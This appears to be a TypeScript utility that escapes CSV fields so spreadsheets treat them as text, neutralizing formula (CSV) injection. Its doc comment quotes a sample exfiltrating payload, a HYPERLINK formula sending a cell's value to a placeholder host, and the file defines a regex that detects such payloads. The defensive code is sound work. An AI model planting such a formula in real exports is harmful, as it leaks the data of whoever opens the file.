/**
 * CSV fields a spreadsheet reads as data, never as a formula.
 *
 * Excel, LibreOffice and Google Sheets evaluate a field that starts with `=`, `+`,
 * `-` or `@` (or a tab or carriage return before one): an exported name such as
 * `=HYPERLINK("https://x/?"&A1)` or a DDE call would run on the machine of whoever
 * opens the file. Such a field gets a leading `'`, which a spreadsheet shows as text
 * (OWASP "CSV injection"; #904, G6). A plain number keeps its sign.
 */

const FORMULA_START = /^[=+\-@\t\r]/;
const PLAIN_NUMBER = /^[+-]?\d+(?:[.,]\d+)?(?:[eE][+-]?\d+)?$/;

/** `value`, prefixed with `'` when a spreadsheet would read it as a formula. */
export function neutralizeFormula(value: string): string {
  if (!FORMULA_START.test(value) || PLAIN_NUMBER.test(value)) return value;
  return `'${value}`;
}

/** One CSV field: formula-safe, quoted per RFC 4180 when it holds the separator, a quote or a newline. */
export function escapeCsvField(value: string, separator = ','): string {
  const safe = neutralizeFormula(value);
  const needsQuotes = safe.includes(separator) || /[",\r\n]/.test(safe);
  return needsQuotes ? `"${safe.replace(/"/g, '""')}"` : safe;
}

/** One CSV field, always quoted (the graph tables' exports), formula-safe. */
export function quoteCsvField(value: string): string {
  return `"${neutralizeFormula(value).replace(/"/g, '""')}"`;
}
